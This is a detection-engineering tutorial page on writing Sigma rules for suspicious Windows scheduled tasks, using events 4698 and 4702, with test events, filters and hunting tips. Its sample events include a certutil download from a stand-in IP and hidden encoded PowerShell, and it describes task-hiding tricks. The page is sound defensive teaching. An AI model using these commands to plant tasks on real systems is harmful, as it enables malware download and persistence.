# Scheduled tasks

> Catch scheduled tasks that run from user folders or script hosts, from event 4698 instead of the schtasks command line.

Source: https://detection.studio/docs/deeper/scheduled-tasks

A task you recognise from yesterday's maintenance run can start a different program today. Check the task's history to see whether someone changed its action, then look for evidence that it ran.

> [!TIP] Page summary
> - Turn on "Audit Other Object Access Events" and alert on Security event 4698 when the task XML points at a user-writable folder or a script host.
> - Match the unexpanded forms too (`%LocalAppData%`, `%Temp%`, `%ComSpec%`), because PowerShell and the COM API store them as typed.
> - Copy the rule for event 4702 so a hijacked Microsoft task is caught as well, and exclude per-user updaters in a [filter file](https://detection.studio/docs/filtering).

## Logs to collect

| Log | Written when | Setting |
| --- | --- | --- |
| [Security 4698](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/event-4698) | A new scheduled task is registered through the Task Scheduler, whichever tool asked for it | [Audit](https://detection.studio/docs/sources/windows#audit-policy) "Other Object Access Events" for success |

## Tasks without schtasks

A rule on `schtasks.exe /create` catches commodity loaders and misses an operator who talks to the Task Scheduler service directly. `Register-ScheduledTask` in PowerShell, the `Schedule.Service` COM object in a VBScript, and every C2 framework's built-in task module all do that. No `schtasks.exe` process is created. The quieter operators edit the action of a task that already exists, such as a Microsoft maintenance task, which leaves no new task name to spot in a listing either.

Security events 4698 and 4702 record a task whichever API made it. The Task Scheduler service writes the events itself. Event 4698 records a new task and 4702 an updated one. Both carry the full task XML, in `TaskContent` and `TaskContentNew` respectively.

| Source | Event | Tells you |
| --- | --- | --- |
| Security | 4698 | A new task, with the creating account in `SubjectUserName` and the whole XML in `TaskContent` |
| Security | 4702 | A changed task, with the new XML in `TaskContentNew` |
| TaskScheduler operational | 106, 140, 141 | Registered, updated and deleted, by name only |
| TaskScheduler operational | 129 | The task started a process, with its `Path` |

Seeing event 4698 tells you someone registered the task. To confirm it ran, enable the TaskScheduler operational log and look for event 129. As SigmaHQ's [execution from suspicious locations](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/builtin/taskscheduler/win_taskscheduler_execution_from_susp_locations.yml) rule notes, that log is off by default.

## Common rule failures

This trimmed version of SigmaHQ's 4698 rule alerts on a suspicious folder or a script host, and leaves the noise to filters, while SigmaHQ requires the two together, which misses a plain EXE dropped in `AppData`.

```sigma live exercise focus="6-21"
title: Scheduled task runs from a user folder or script host
logsource:
  product: windows
  service: security
detection:
  selection_eid:
    EventID: 4698
  selection_paths:
    TaskContent|contains:
      - '\AppData\'
      - '\Users\Public\'
      - '\Windows\Temp\'
      - '\ProgramData\'
  selection_hosts:
    TaskContent|contains:
      - 'powershell'
      - 'pwsh'
      - 'mshta'
      - 'rundll32'
      - 'regsvr32'
      - 'wscript'
      - 'cscript'
      - 'cmd.exe</Command>'
  condition: selection_eid and (selection_paths or selection_hosts)
level: medium
```
```json events
[
  {"_expect": true, "_note": "schtasks creates a logon task that runs a payload from the Public folder", "EventID": 4698, "SubjectUserName": "alice", "TaskName": "\\ContosoSync", "TaskContent": "<Task><Triggers><LogonTrigger/></Triggers><Actions><Exec><Command>C:\\Users\\Public\\svc.exe</Command></Exec></Actions></Task>"},
  {"_expect": true, "_note": "A loader registers a task that runs hidden, encoded PowerShell", "EventID": 4698, "SubjectUserName": "alice", "TaskName": "\\Microsoft\\Windows\\Maintenance\\Cleanup", "TaskContent": "<Task><Triggers><TimeTrigger/></Triggers><Actions><Exec><Command>powershell.exe</Command><Arguments>-w hidden -nop -enc SQBFAFgA</Arguments></Exec></Actions></Task>"},
  {"_expect": true, "_note": "Register-ScheduledTask stores the AppData path as an unexpanded variable", "EventID": 4698, "SubjectUserName": "alice", "TaskName": "\\EdgeUpdateCore", "TaskContent": "<Task><Triggers><LogonTrigger/></Triggers><Actions><Exec><Command>%LocalAppData%\\Microsoft\\EdgeCore\\msedgeupd.exe</Command></Exec></Actions></Task>"},
  {"_expect": true, "_note": "A COM-created task starts cmd through the ComSpec variable", "EventID": 4698, "SubjectUserName": "alice", "TaskName": "\\Updater", "TaskContent": "<Task><Triggers><BootTrigger/></Triggers><Actions><Exec><Command>%ComSpec%</Command><Arguments>/c certutil -urlcache -f http://203.0.113.7/p.txt %Temp%\\p.exe</Arguments></Exec></Actions></Task>"},
  {"_expect": false, "_note": "Google Update registers its machine-wide updater from Program Files", "EventID": 4698, "SubjectUserName": "SYSTEM", "TaskName": "\\GoogleUpdateTaskMachineUA", "TaskContent": "<Task><Triggers><TimeTrigger/></Triggers><Actions><Exec><Command>C:\\Program Files (x86)\\Google\\Update\\GoogleUpdate.exe</Command><Arguments>/ua /installsource scheduler</Arguments></Exec></Actions></Task>"}
]
```

The rule misses the two tasks registered through `Register-ScheduledTask` and COM. Before reading on, look at the `<Command>` values in those events and work out which strings the rule needs.

## How to fix it

> [!SUCCESS]- Show the answer
> The missed tasks hold `%LocalAppData%` and `%ComSpec%` in their XML instead of the folder and binary names. The fix adds those forms. PowerShell's `New-ScheduledTaskAction` and the COM API store the string as the operator typed it. Task Scheduler expands it at run time. `schtasks /tr` runs inside `cmd.exe`, which expands `%LocalAppData%` before the task is saved. Most rules only ever see the expanded path. SigmaHQ's [schtasks environment folder](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_schtasks_env_folder.yml) rule lists `%AppData%` and `%Public%` the same way.
>
> Per-user updaters are the main source of noise. OneDrive registers one task per user that runs from `%LocalAppData%`, which the fixed rule now matches, so the filter below lets it through by task name and full command together. The last event is an operator who borrowed the OneDrive task name for their own payload.

```sigma live focus="14-19,30"
title: Scheduled task runs from a user folder or script host
id: 5b2e7c41-8d3a-4f19-a6e2-1c9d4b7f0e83
logsource:
  product: windows
  service: security
detection:
  selection_eid:
    EventID: 4698
  selection_paths:
    TaskContent|contains:
      - '\AppData\'
      - '\Users\Public\'
      - '\Windows\Temp\'
      - '\ProgramData\'
      - '%AppData%'
      - '%LocalAppData%'
      - '%Temp%'
      - '%Public%'
      - '%ProgramData%'
  selection_hosts:
    TaskContent|contains:
      - 'powershell'
      - 'pwsh'
      - 'mshta'
      - 'rundll32'
      - 'regsvr32'
      - 'wscript'
      - 'cscript'
      - 'cmd.exe</Command>'
      - '%ComSpec%'
  condition: selection_eid and (selection_paths or selection_hosts)
level: medium
```
```json events
[
  {"_expect": true, "_note": "schtasks creates a logon task that runs a payload from the Public folder", "EventID": 4698, "SubjectUserName": "alice", "TaskName": "\\ContosoSync", "TaskContent": "<Task><Triggers><LogonTrigger/></Triggers><Actions><Exec><Command>C:\\Users\\Public\\svc.exe</Command></Exec></Actions></Task>"},
  {"_expect": true, "_note": "A loader registers a task that runs hidden, encoded PowerShell", "EventID": 4698, "SubjectUserName": "alice", "TaskName": "\\Microsoft\\Windows\\Maintenance\\Cleanup", "TaskContent": "<Task><Triggers><TimeTrigger/></Triggers><Actions><Exec><Command>powershell.exe</Command><Arguments>-w hidden -nop -enc SQBFAFgA</Arguments></Exec></Actions></Task>"},
  {"_expect": true, "_note": "Register-ScheduledTask stores the AppData path as an unexpanded variable", "EventID": 4698, "SubjectUserName": "alice", "TaskName": "\\EdgeUpdateCore", "TaskContent": "<Task><Triggers><LogonTrigger/></Triggers><Actions><Exec><Command>%LocalAppData%\\Microsoft\\EdgeCore\\msedgeupd.exe</Command></Exec></Actions></Task>"},
  {"_expect": true, "_note": "A COM-created task starts cmd through the ComSpec variable", "EventID": 4698, "SubjectUserName": "alice", "TaskName": "\\Updater", "TaskContent": "<Task><Triggers><BootTrigger/></Triggers><Actions><Exec><Command>%ComSpec%</Command><Arguments>/c certutil -urlcache -f http://203.0.113.7/p.txt %Temp%\\p.exe</Arguments></Exec></Actions></Task>"},
  {"_expect": false, "_note": "Google Update registers its machine-wide updater from Program Files", "EventID": 4698, "SubjectUserName": "SYSTEM", "TaskName": "\\GoogleUpdateTaskMachineUA", "TaskContent": "<Task><Triggers><TimeTrigger/></Triggers><Actions><Exec><Command>C:\\Program Files (x86)\\Google\\Update\\GoogleUpdate.exe</Command><Arguments>/ua /installsource scheduler</Arguments></Exec></Actions></Task>"},
  {"_expect": false, "_note": "OneDrive registers its per-user updater task", "EventID": 4698, "SubjectUserName": "alice", "TaskName": "\\OneDrive Standalone Update Task-S-1-5-21-1004336348-1177238915-682003330-1104", "TaskContent": "<Task><Triggers><TimeTrigger/></Triggers><Actions><Exec><Command>%localappdata%\\Microsoft\\OneDrive\\OneDriveStandaloneUpdater.exe</Command><Arguments>/reporting</Arguments></Exec></Actions></Task>"},
  {"_expect": true, "_note": "An operator names their task after the OneDrive updater", "EventID": 4698, "SubjectUserName": "alice", "TaskName": "\\OneDrive Standalone Update Task-S-1-5-21-1004336348-1177238915-682003330-1104", "TaskContent": "<Task><Triggers><LogonTrigger/></Triggers><Actions><Exec><Command>%localappdata%\\Temp\\odu.exe</Command></Exec></Actions></Task>"}
]
```
```yaml filter focus="8-10"
title: OneDrive per-user updater task
logsource:
  product: windows
  service: security
filter:
  rules:
    - 5b2e7c41-8d3a-4f19-a6e2-1c9d4b7f0e83 # Scheduled task runs from a user folder or script host
  selection:
    TaskName|startswith: '\OneDrive Standalone Update Task-S-1-5-21-'
    TaskContent|contains: '<Command>%localappdata%\Microsoft\OneDrive\OneDriveStandaloneUpdater.exe</Command>'
  condition: not selection
```

The filter needs the task name and the exact command to agree. The borrowed name still alerts. It still trusts a path the user can write to, so a payload saved as `OneDriveStandaloneUpdater.exe` in that folder would pass, which is the same trade-off as the Spotify filter on [Run keys](https://detection.studio/docs/deeper/run-keys).

## Hijacked and hidden tasks

An operator who knows about 4698 will edit an existing task instead. That writes 4702 with the new XML in `TaskContentNew`. You can deploy a second copy of the fixed rule with `EventID: 4702` and the field renamed, as SigmaHQ's [Suspicious Scheduled Task Update](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/builtin/security/win_security_susp_scheduled_task_update.yml) does. You should give it high severity. Administrators rarely repoint a Microsoft task at `AppData`.

Hiding a task needs SYSTEM and happens after creation. The 4698 event is already in your SIEM by then. Tarrask, the HAFNIUM tool Microsoft described in 2022, hid its tasks from `schtasks /query` and the Task Scheduler console by deleting the task's security descriptor from the registry. A related trick zeroes the task's `Index` value under `TaskCache\Tree`. SigmaHQ's [index tamper rule](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/registry/registry_set/registry_set_hide_scheduled_task_via_index_tamper.yml) catches that one with Sysmon registry events.

Only the 4702 copy and the index tamper rule should page anyone. The 4698 rule runs at medium and goes to triage. Enterprise software registers tasks all day. If 4698 stops arriving from a host altogether, you're looking at an audit policy change, which [Log tampering](https://detection.studio/docs/deeper/log-tampering) covers with event 4719.

## Hunting tips

You can hunt Impacket's `atexec.py` even when the command is clean. Events 4698 and 4699 for the same `TaskName` arrive seconds apart. Its [source](https://github.com/fortra/impacket/blob/master/examples/atexec.py) registers a task in the root folder named eight random letters, with `<Hidden>true</Hidden>`, `S-1-5-18` as the user and `cmd.exe /C <command> > %windir%\Temp\<name>.tmp 2>&1` as the action. It runs the task, then deletes it. Correlate those two events per host and task name within a minute, and you'll also catch other remote task tools that clean up after themselves the same way.

A path rule won't see a payload that sits under `C:\Windows`. In a ransomware case Microsoft's incident responders [wrote up](https://www.microsoft.com/en-us/security/blog/2022/10/18/defenders-beware-a-case-for-post-ransomware-investigations/), the actor installed OpenSSH in `C:\Windows\OpenSSH` and renamed `ssh.exe` to `svchost.exe` there. It then used a SYSTEM scheduled task to hold an SSH connection to their server on TCP 443. Alert when event 129's `Path` names a system binary outside `System32`, as [masquerading](https://detection.studio/docs/deeper/masquerading) covers, and a task that starts `svchost.exe` from `C:\Windows\OpenSSH` stands out.

## Testing with Atomic Red Team

The first [Atomic Red Team test](https://detection.studio/docs/detection-as-code/deployment#run-one-atomic-by-hand) registers a task that decodes a PowerShell command from the registry, and the fixed rule should alert on its event 4698. The second shouldn't alert. It registers `calc.exe` through the PowerShell cmdlets, and the rule judges what a task runs. If neither one produces a 4698 at all, turn on the Other Object Access Events audit subcategory on that host.

```powershell
$encoded = 'e895677d-4f06-49ab-91b6-ae3742d0a2ba'
$calc = 'af9fd58f-c4ac-4bf2-a9ba-224b71ff25fd'
Invoke-AtomicTest T1053.005 -TestGuids $encoded
Invoke-AtomicTest T1053.005 -TestGuids $calc
Invoke-AtomicTest T1053.005 -TestGuids $encoded, $calc -Cleanup
```

## Recordings in Labs

| Atomic Red Team test | Rules matched |
| --- | --- |
| [Scheduled Task Executing Base64 Encoded Commands From Registry](https://detection.studio/labs/replay?test=T1053.005-7) | 4, up to high |
| [Powershell Cmdlet Scheduled Task](https://detection.studio/labs/replay?test=T1053.005-4) | 1, up to medium |
| [Scheduled Task ("Ghost Task") via Registry Key Manipulation](https://detection.studio/labs/replay?test=T1053.005-10), 0:47 video | 8, up to high |

## Sigma rules on GitHub

| Rule | Repository | Covers |
| --- | --- | --- |
| [Scheduled Task Executed Uncommon LOLBIN](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/builtin/taskscheduler/win_taskscheduler_lolbin_execution_via_task_scheduler.yml) | SigmaHQ/sigma | Event 129 when a task starts `mshta`, `regsvr32`, `wscript` or similar |
| [Removal Of SD Value to Hide Schedule Task - Registry](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/registry/registry_delete/registry_delete_schtasks_hide_task_via_sd_value_removal.yml) | SigmaHQ/sigma | The Tarrask trick of deleting the task's `SD` value |
| [Scheduled TaskCache Change by Uncommon Program](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/registry/registry_set/registry_set_taskcache_entry.yml) | SigmaHQ/sigma | `TaskCache` writes by anything other than the Task Scheduler service, which catches tasks written straight to the registry |
| [Persistence and Execution via GPO Scheduled Task](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/builtin/security/win_security_gpo_scheduledtasks.yml) | SigmaHQ/sigma | Events 5136 and 5145 for a `ScheduledTasks.xml` pushed through Group Policy, a common ransomware deployment step |
| [Powershell Create Scheduled Task](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/powershell/powershell_script/posh_ps_cmdlet_scheduled_task.yml) | SigmaHQ/sigma | `Register-ScheduledTask` and the CIM class in script block logs, the PowerShell route that skips `schtasks.exe` |
| [Important Scheduled Task Deleted/Disabled](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/builtin/security/win_security_susp_scheduled_task_delete_or_disable.yml) | SigmaHQ/sigma | Events 4699 and 4701 for Defender, backup and System Restore tasks before encryption |
| [Impacket AtExec Suspicious Registry Modification](https://github.com/mbabinski/Sigma-Rules/blob/main/2023_Impacket/atexec/win_registry_events_impacket_atexec.yml) | mbabinski/Sigma-Rules | Experimental. A regex for the eight-letter task key `atexec.py` creates under `TaskCache\Tree` |

## References

- [SigmaHQ: Suspicious Scheduled Task Creation](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/builtin/security/win_security_susp_scheduled_task_creation.yml)
- [SigmaHQ: Suspicious Scheduled Task Update](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/builtin/security/win_security_susp_scheduled_task_update.yml)
- [SigmaHQ: Schedule Task Creation From Env Variable Or Potentially Suspicious Path Via Schtasks.EXE](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_schtasks_env_folder.yml)
- [SigmaHQ: Scheduled Task Executed From A Suspicious Location](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/builtin/taskscheduler/win_taskscheduler_execution_from_susp_locations.yml)
- [SigmaHQ: Hide Schedule Task Via Index Value Tamper](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/registry/registry_set/registry_set_hide_scheduled_task_via_index_tamper.yml)
- [Microsoft: Tarrask malware uses scheduled tasks for defense evasion](https://www.microsoft.com/en-us/security/blog/2022/04/12/tarrask-malware-uses-scheduled-tasks-for-defense-evasion/)
- [Microsoft: Defenders beware, a case for post-ransomware investigations](https://www.microsoft.com/en-us/security/blog/2022/10/18/defenders-beware-a-case-for-post-ransomware-investigations/)
- [Impacket: atexec.py source](https://github.com/fortra/impacket/blob/master/examples/atexec.py)
- [ATT&CK T1053.005: Scheduled Task](https://attack.mitre.org/techniques/T1053/005/)
